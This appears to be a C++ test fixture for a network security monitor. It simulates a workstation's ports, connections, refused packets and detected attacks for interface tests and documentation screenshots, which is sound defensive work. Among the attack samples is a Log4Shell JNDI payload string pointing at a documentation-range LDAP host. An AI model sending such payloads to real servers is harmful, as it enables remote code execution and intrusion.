/// @file DemoService.h
/// Service on a simulated computer, for the tests of the interface and the images of
/// the documentation. The network of the real computer is never read. The addresses
/// belong to the ranges reserved for documentation (RFC 5737 and RFC 3849).
#pragma once

#include "PacketBuilder.h"
#include "TestSupport.h"
#include "client/ManagerClient.h"
#include "sensor/Detectors.h"
#include "sensor/Sensor.h"

#include <QPointer>

#include <cmath>

namespace netguard::testing_support {

/// Client in the same process, that records the requests and can replace the answers.
class DemoClient final : public ManagerClient
{
public:
    explicit DemoClient(ManagerService& service) : m_dispatcher(service, m_authorizer)
    {
        connect(&service, &ManagerService::stateChanged, this, &ManagerClient::stateChanged);
        connect(&service, &ManagerService::flowBlocked, this, &ManagerClient::flowBlocked);
        connect(&service, &ManagerService::attackDetected, this, &ManagerClient::attackDetected);
        connect(&service, &ManagerService::eventRecorded, this, &ManagerClient::eventRecorded);
    }

    void request(const QString& name, const QJsonObject& arguments, QObject* context,
                 Reply callback) override
    {
        // Same rule as the real client: nothing is called for a closed window.
        const Reply reply = [guard = QPointer<QObject>(context),
                             callback](const Result<QJsonValue>& result) {
            if (guard) {
                callback(result);
            }
        };
        requests.append({name, arguments});
        if (failures.contains(name)) {
            reply(std::unexpected(failures.take(name)));
        } else if (answers.contains(name)) {
            reply(answers.value(name));
        } else {
            m_dispatcher.dispatch(name, arguments, Caller{{}, 1, 0}, reply);
        }
    }
    bool isAvailable() const override { return m_available; }
    void setAvailable(bool available)
    {
        m_available = available;
        emit availabilityChanged(available);
    }
    /// Arguments of the latest request with this name.
    [[nodiscard]] QJsonObject last(const QString& name) const
    {
        for (auto it = requests.crbegin(); it != requests.crend(); ++it) {
            if (it->first == name) {
                return it->second;
            }
        }
        return {};
    }
    [[nodiscard]] qsizetype count(const QString& name) const
    {
        return std::ranges::count(requests, name, &QPair<QString, QJsonObject>::first);
    }

    QList<QPair<QString, QJsonObject>> requests;
    QMap<QString, QJsonValue> answers; ///< Replace those of the service.
    QMap<QString, Error> failures;     ///< Returned once.

private:
    OpenAuthorizer m_authorizer;
    RequestDispatcher m_dispatcher;
    bool m_available{true};
};

/// Workstation with a few services, and the packets that it receives.
struct DemoService
{
    DemoService()
    {
        const auto port = [](Protocol protocol, const char* address, int number,
                             const char* service, const char* program, const char* user,
                             PortScope scope) {
            ListeningPort item;
            item.protocol = protocol;
            item.family =
                QLatin1String(address).contains(QLatin1Char(':')) ? IpFamily::V6 : IpFamily::V4;
            item.address = QLatin1String(address);
            item.port = number;
            item.service = QLatin1String(service);
            item.process = {900 + number, QLatin1String(program),
                            QStringLiteral("/usr/sbin/") + QLatin1String(program),
                            QLatin1String(user)};
            item.scope = scope;
            return item;
        };
        using enum PortScope;
        fixture.probe->closed = {6379};
        fixture.processes->ports = {
            port(Protocol::Tcp, "0.0.0.0", 22, "ssh", "sshd", "root", Everywhere),
            port(Protocol::Tcp, "::", 22, "ssh", "sshd", "root", Everywhere),
            port(Protocol::Tcp, "0.0.0.0", 80, "http", "nginx", "www-data", Everywhere),
            port(Protocol::Tcp, "0.0.0.0", 443, "https", "nginx", "www-data", Everywhere),
            port(Protocol::Tcp, "0.0.0.0", 6379, "redis", "redis-server", "redis", Everywhere),
            port(Protocol::Udp, "0.0.0.0", 5353, "mdns", "avahi-daemon", "avahi", Everywhere),
            port(Protocol::Tcp, "127.0.0.1", 631, "ipp", "cupsd", "root", Computer),
            port(Protocol::Tcp, "127.0.0.1", 5432, "postgresql", "postgres", "postgres", Computer)};
        const auto connection = [](Direction direction, Protocol protocol, const char* remote,
                                   int remotePort, int localPort, const char* program,
                                   const char* user) {
            const QString local = QStringLiteral("192.0.2.10");
            Connection item;
            item.direction = direction;
            item.ends = direction == Direction::Out
                            ? Endpoints{protocol,  IpFamily::V4,          local,
                                        localPort, QLatin1String(remote), remotePort}
                            : Endpoints{protocol,   IpFamily::V4, QLatin1String(remote),
                                        remotePort, local,        localPort};
            item.state = QStringLiteral("established");
            item.process = {4000 + localPort, QLatin1String(program),
                            QStringLiteral("/usr/bin/") + QLatin1String(program),
                            QLatin1String(user)};
            return item;
        };
        using enum Direction;
        fixture.processes->open = {
            connection(Out, Protocol::Tcp, "198.51.100.20", 443, 51234, "firefox", "alice"),
            connection(Out, Protocol::Quic, "198.51.100.77", 443, 40022, "firefox", "alice"),
            connection(Out, Protocol::Tcp, "198.51.100.5", 993, 51240, "thunderbird", "alice"),
            connection(In, Protocol::Tcp, "192.0.2.33", 50122, 22, "sshd", "root"),
            connection(In, Protocol::Tcp, "203.0.113.90", 61002, 443, "nginx", "www-data"),
            connection(Out, Protocol::Udp, "192.0.2.1", 53, 38011, "systemd-resolve",
                       "systemd-resolve")};
        fixture.service->start().value();
        client = std::make_unique<DemoClient>(*fixture.service);
    }

    /// Passes a packet through the real decoder, as if the firewall had refused it.
    void refuse(const Buffer& bytes, const ProcessInfo& process = {})
    {
        fixture.processes->process = process;
        RefusedPacket refused;
        refused.packet = decode({bytes.data(), bytes.size()}, LinkType::Ip);
        refused.packet.interface = QStringLiteral("eth0");
        refused.packet.outgoing = !process.name.isEmpty();
        fixture.sensor->say({{"type", "blocked"}, {"flow", toJson(toBlockedFlow(refused))}});
    }
    void attack(const char* detector, const char* source, int port, const char* evidence,
                bool verified = false, int count = 1)
    {
        static const auto catalog = SignatureCatalog::parse(
            readFile(QStringLiteral(NETGUARD_SOURCE_DATA "/catalog/attacks.json")));
        const auto info = catalog->info(QLatin1String(detector));
        Attack item;
        item.detector = info.id;
        item.name = info.name;
        item.cves = info.cves;
        item.severity = info.severity;
        item.osi = info.osi;
        item.ends = {
            Protocol::Tcp, IpFamily::V4, QLatin1String(source), 45110, QStringLiteral("192.0.2.10"),
            port};
        item.evidence = QLatin1String(evidence);
        item.verified = verified;
        item.count = count;
        item.first = item.last = QDateTime::currentDateTime();
        fixture.sensor->say({{"type", "attack"}, {"attack", toJson(item)}});
    }
    void traffic()
    {
        double received = 0, sent = 0;
        for (int i = 0; i < 121; ++i) {
            received += 420'000 * (1.3 + std::sin(i / 9.0)) + (i > 70 && i < 84 ? 2'600'000 : 0);
            sent += 110'000 * (1.2 + std::cos(i / 6.0)) + (i > 95 && i < 104 ? 900'000 : 0);
            fixture.sensor->say({{"type", "statistics"},
                                 {"received", received},
                                 {"sent", sent},
                                 {"packets", i * 900},
                                 {"lost", 0}});
        }
    }
    /// Refused packets of several layers, connections and attacks.
    void populate()
    {
        const char* self = "192.0.2.10";
        const TcpOptions linux{
            .options = Buffer{2, 4, 5, 0xb4, 4, 2, 8, 10, 0, 0, 0, 1, 0, 0, 0, 0, 1, 3, 3, 7}};
        const TcpOptions windows{.window = 65535,
                                 .options = Buffer{2, 4, 5, 0xb4, 1, 3, 3, 8, 1, 1, 4, 2}};
        refuse(ip("192.0.2.45", "192.0.2.255", 17, udpDatagram(137, 137, QByteArray(50, 'C'))));
        refuse(ip("203.0.113.61", self, 6, tcpSegment(52011, 23, linux), {.ttl = 49}));
        refuse(ip("203.0.113.61", self, 6, tcpSegment(52012, 23, linux), {.ttl = 49}));
        refuse(ip("2001:db8::bad", "2001:db8::10", 6, tcpSegment(50100, 8080, linux)));
        refuse(ip("203.0.113.9", self, 17,
                  udpDatagram(
                      5060, 5060,
                      "OPTIONS sip:100@192.0.2.10 SIP/2.0\r\nVia: SIP/2.0/UDP 203.0.113.9\r\n\r\n"),
                  {.ttl = 52}));
        refuse(ip(self, "198.51.100.66", 6, tcpSegment(40100, 4444, linux)),
               {5121, QStringLiteral("updater"), QStringLiteral("/tmp/.cache/updater"),
                QStringLiteral("alice")});
        refuse(ip("203.0.113.80", self, 6, tcpSegment(61200, 3389, windows), {.ttl = 113}));
        for (const auto& item : fixture.processes->open) {
            fixture.sensor->say({{"type", "connection"}, {"ends", toJson(item.ends)}});
        }
        attack("scan.syn", "203.0.113.61", 0, "24 ports in 10 seconds: 21,22,23,25,80,110", false,
               24);
        attack("web.log4shell", "203.0.113.90", 80,
               "GET / HTTP/1.1 User-Agent: ${jndi:ldap://203.0.113.90/a}", true);
        attack("login.ssh", "203.0.113.44", 22, "14 connections in one minute", true, 14);
        attack("arp.spoofing", "192.0.2.1", 0,
               "192.0.2.1 moved from 02:00:5e:00:53:01 to 02:00:5e:00:53:66");
        attack("icmp.ping-of-death", "203.0.113.7", 0, "The fragments make 65 612 bytes");
        traffic();
    }

    ServiceFixture fixture{true};
    std::unique_ptr<DemoClient> client;
};

} // namespace netguard::testing_support
